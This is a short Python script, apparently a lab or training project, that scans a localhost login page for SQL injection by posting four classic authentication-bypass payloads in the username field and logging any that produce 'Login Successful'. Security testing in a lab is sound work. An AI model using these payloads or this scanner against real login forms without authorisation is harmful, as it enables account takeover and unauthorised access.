import requests
import threading
import time

TARGET_URL = "http://localhost:8080/Syntecxhub_Project1_SQL_Injection_Scanner/login.php"

payloads = [
    "admin' OR '1'='1",
    "' OR '1'='1",
    "admin' -- ",
    "' OR 1=1 -- "
]

lock = threading.Lock()

def test_payload(payload):

    try:

        data = {
            "username": payload,
            "password": "123",
            "login": "Login"
        }

        response = requests.post(
            TARGET_URL,
            data=data,
            allow_redirects=True
        )

        print("\n" + "=" * 50)
        print("Payload:", payload)
        print("Status:", response.status_code)

        if "Login Successful" in response.text:
            result = f"[+] Vulnerability Detected with payload: {payload}"

            print(result)

            with open("report.txt", "a") as file:
                file.write(result + "\n")

        else:
            print("Response did not contain Login Successful")

            with open("debug.html", "w", encoding="utf-8") as file:
                file.write(response.text)

        print("=" * 50)

        time.sleep(1)

    except Exception as e:
        print("[ERROR]", e)

print("=" * 50)
print("SQL Injection Scanner Started")
print("=" * 50)

open("report.txt", "w").close()

threads = []

for payload in payloads:
    t = threading.Thread(target=test_payload, args=(payload,))
    threads.append(t)
    t.start()

for t in threads:
    t.join()

print("\nScan Completed")
print("Report saved as report.txt")